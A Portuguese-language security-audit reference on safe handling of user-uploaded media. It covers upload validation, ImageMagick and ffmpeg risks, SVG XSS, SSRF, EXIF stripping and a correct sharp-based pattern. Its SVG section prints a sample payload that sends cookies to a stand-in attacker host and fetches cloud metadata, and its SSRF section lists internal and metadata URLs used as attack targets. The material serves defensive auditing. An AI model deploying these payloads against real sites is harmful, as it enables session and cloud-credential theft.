# Processamento de mídia (upload, imagem, vídeo, SVG, SSRF)

> Consultado por: auditor-interface. Fonte: estudo-base 05 + OWASP File Upload Cheat Sheet, OWASP SSRF Prevention Cheat Sheet, ImageMagick Security Policy, CVE-2016-3714 (ImageTragick), ffmpeg security advisories, libvips docs, EFF (privacidade de EXIF).
>
> Validação de upload por magic bytes já está detalhada em `references/ai-vibe-coding.md`, **ITEM 17** (por que, código, severidade). Aqui só se referencia; não duplicar.

## Princípio operacional

**Processar mídia enviada por usuário é execução remota de código por padrão, se não houver precaução.** ImageMagick teve vulnerabilidade categórica (ImageTragick, CVE-2016-3714) que executava comandos embutidos em arquivos de imagem; ffmpeg pode buscar URLs internas via playlists HLS (SSRF). Um polyglot (arquivo que é imagem válida e também HTML/JS) vira XSS se servido com tipo errado. EXIF vaza GPS. Regra: validar o tipo real, limitar tamanho e dimensões, re-encodar em worker isolado, stripar metadados e servir de domínio separado com `nosniff`.

## O que procurar no código

- Upload: rotas com `multipart/form-data`, `multer`, `formidable`, `busboy`, `UploadFile` (FastAPI), presigned URLs (`getSignedUrl`, `createPresignedPost`), `supabase.storage.upload`
- Processamento: `sharp`, `jimp`, `gm`, `imagemagick`, `child_process.exec('convert ...')`, `fluent-ffmpeg`, `ffmpeg`, `pdf-lib`, `pdf2pic`, `libvips`
- Tipo: `file-type`, `python-magic`, `mimemagic` (bom) vs `file.mimetype`, `originalname.endsWith` (ruim)
- Fetch de URL do usuário: `fetch(req.body.url)`, `axios.get(imageUrl)`, "importar imagem por link", avatar por URL, preview de link

```bash
grep -rnE "originalname|\.endsWith\(['\"]\.(png|jpe?g|gif|svg)" .
grep -rnE "file\.mimetype|req\.file\.type|content_type ==" .
grep -rnE "file-type|fileTypeFromBuffer|python-magic|magic\.from_buffer" .   # ausência = achado
grep -rnE "limits:\s*\{|fileSize|MAX_CONTENT_LENGTH|client_max_body_size" .
grep -rnE "limitInputPixels|max_pixels|MAX_IMAGE_PIXELS" .
grep -rnE "image/svg\+xml|\.svg" .
grep -rnE "DOMPurify|svg-sanitizer|sanitize-svg" .
grep -rnE "policy\.xml" . ; grep -rnE "exec\(.*(convert|magick|ffmpeg)" .
grep -rnE "protocol_whitelist" .
grep -rnE "fetch\((req\.|body\.|params\.|query\.)|axios\.get\((req\.|url)" .
grep -rnE "X-Content-Type-Options|nosniff" .
grep -rnE "withMetadata\(|-strip|exiftool" .
```

## Checks com severidade

| Check | Severidade |
|---|---|
| Upload sem validação de MIME real (só extensão ou `Content-Type` do cliente) — ver `ai-vibe-coding.md` ITEM 17 | ALTO (CRÍTICO se servido sem `nosniff` ou processado por ImageMagick) |
| Bucket/rota servindo upload direto com `Content-Type` vindo do usuário (HTML/SVG upload vira XSS) | ALTO |
| SVG aceito sem sanitização ou servido na mesma origem do app | ALTO (XSS; SSRF se rasterizado no servidor) |
| SSRF por URL de imagem: servidor baixa URL fornecida pelo usuário sem allowlist/bloqueio de IP interno | ALTO (CRÍTICO se alcança metadata da nuvem) |
| ImageMagick com `policy.xml` padrão (coders perigosos habilitados) ou versão pré-correção do ImageTragick | ALTO |
| ffmpeg processando input do usuário sem `-protocol_whitelist` e sem sandbox de rede | ALTO |
| Sem limite de tamanho de arquivo | ALTO (DoS por disco cheio) |
| Sem limite de resolução/pixels | ALTO (decompression bomb) |
| Nome original do arquivo usado no caminho de storage (`../../`) | ALTO (path traversal) |
| EXIF/GPS não removido | MÉDIO em SaaS de foto / perfil público |
| Sem antivírus em upload público de documentos | MÉDIO (depende do contexto) |
| Conversão de vídeo/imagem pesada dentro do request síncrono | MÉDIO (deveria ser job em fila) |
| Sem timeout duro de processamento / retry infinito na fila | MÉDIO |
| Sem CSP `img-src`/`media-src` restritiva | BAIXO |

## SVG com script

SVG é XML executável. Este arquivo "é uma imagem":
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://atacante.com/?c='+document.cookie)">
  <script>alert(document.domain)</script>
  <image href="http://169.254.169.254/latest/meta-data/" />
</svg>
```
- Aberto direto no navegador na mesma origem do app → executa JavaScript com a sessão do usuário (XSS armazenado).
- Rasterizado no servidor (ImageMagick/librsvg) → `href` externo pode fazer o servidor buscar URL interna (SSRF).

**Defesa:** rejeitar SVG se não for essencial; se for, sanitizar (DOMPurify com perfil SVG, `svg-sanitizer`), converter para PNG em worker sem rede, e servir de domínio separado (`usercontent.dominio.com`) com `Content-Disposition: attachment` ou `Content-Security-Policy: script-src 'none'`.

## SSRF por URL de imagem

Funcionalidades "colar link da imagem", "avatar por URL", "gerar preview do link", webhook com imagem: o servidor faz a requisição. O atacante manda `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (credenciais da nuvem), `http://localhost:6379`, `http://10.0.0.5/admin`, ou um domínio que resolve para IP interno (DNS rebinding).

**Defesa:** só `https`; resolver o DNS e bloquear IPs privados, loopback, link-local (`169.254.0.0/16`), `::1`, `fc00::/7` **no IP já resolvido** (e na conexão efetiva, não só antes); não seguir redirects (ou revalidar cada um); timeout e tamanho máximo; worker com egress restrito (ver `infra-rede.md`, IMDSv2).

## Padrão correto

```ts
import { fileTypeFromBuffer } from "file-type";   // detalhe em ai-vibe-coding.md ITEM 17
import sharp from "sharp";
import { randomUUID } from "crypto";

const MAX_BYTES = 5 * 1024 * 1024;
const TIPOS = new Set(["image/jpeg", "image/png", "image/webp"]); // SVG fora

if (buffer.length > MAX_BYTES) throw new Error("Arquivo grande demais");
const tipo = await fileTypeFromBuffer(buffer);
if (!tipo || !TIPOS.has(tipo.mime)) throw new Error("Tipo não permitido");

const saida = await sharp(buffer, { limitInputPixels: 40_000_000 }) // anti pixel bomb
  .rotate()                     // aplica orientação; sharp não copia EXIF por padrão
  .resize(2048, 2048, { fit: "inside" })
  .webp({ quality: 85 })        // re-encode: elimina polyglot
  .toBuffer();

await storage.put(`usuarios/${usuarioId}/${randomUUID()}.webp`, saida, {
  contentType: "image/webp",    // definido pelo servidor, nunca pelo cliente
});
// Servir de usercontent.dominio.com com X-Content-Type-Options: nosniff
```

ImageMagick, se inevitável: `policy.xml` desabilitando coders `MSL, URL, EPHEMERAL, MVG, HTTPS, HTTP, FTP, TEXT, SHOW, WIN, PLT, LABEL, PS, PS2, PS3, EPS, PDF, XPS`, versão atualizada, sem root. Preferir libvips/sharp. ffmpeg: `-protocol_whitelist file,crypto,data` (adicionar http/https só se necessário) em container sem rede.

## Antipadrões

- "A extensão é .jpg, então é imagem"
- Confiar em `Content-Type: image/jpeg` enviado pelo cliente
- ImageMagick com policy padrão, rodando como root
- `ffmpeg -i entrada_do_usuario.m3u8` sem whitelist de protocolo
- Servir SVG de usuário como `image/svg+xml` na mesma origem do app
- Preservar nome original do arquivo no storage
- Processar vídeo de 100MB dentro da requisição HTTP
- Não remover EXIF de foto publicada (GPS de casa)
- `fetch(urlDoUsuario)` no servidor sem bloquear IP interno

## Como explicar ao usuário leigo

- **Magic bytes** [o "DNA" escondido no começo de todo arquivo, que diz o que ele realmente é]. Renomear `virus.exe` para `foto.jpg` muda o nome, não o DNA. Detalhe em `ai-vibe-coding.md` ITEM 17.
- **SVG com script** [uma "imagem" que na verdade é uma página com código dentro]. Como um cartão-postal com um gravador escondido que liga quando alguém olha.
- **SSRF** [convencer o seu servidor a ir buscar algo num lugar onde só ele tem acesso]. Como pedir ao funcionário "pega aquela foto no cofre da empresa e me mostra" — ele tem a chave, o golpista não.
- **Decompression bomb** [arquivo pequeno que, ao abrir, vira um gigante]. Como uma esponja comprimida que ocupa a sala inteira ao molhar e trava o servidor.
- **EXIF** [etiqueta invisível na foto com local exato, data e celular usado]. Publicar sem remover pode revelar o endereço da casa da pessoa.
- **Domínio separado para uploads** [guardar os pacotes de estranhos num galpão fora da loja], para que um pacote "explosivo" não afete a loja.

## Fontes

- OWASP File Upload Cheat Sheet; OWASP SSRF Prevention Cheat Sheet; OWASP guidance sobre SVG
- ImageMagick Security Policy (imagemagick.org/script/security-policy.php); NVD CVE-2016-3714 (ImageTragick)
- ffmpeg security advisories (ffmpeg.org/security.html) e documentação da opção `protocol_whitelist`
- libvips / sharp docs (`limitInputPixels`, metadados)
- EFF Surveillance Self-Defense (metadados de imagem)
- AWS EC2 docs — IMDSv2
- Estudo-base 05, domínio "Processamento de Mídia"
- `references/ai-vibe-coding.md` — ITEM 17
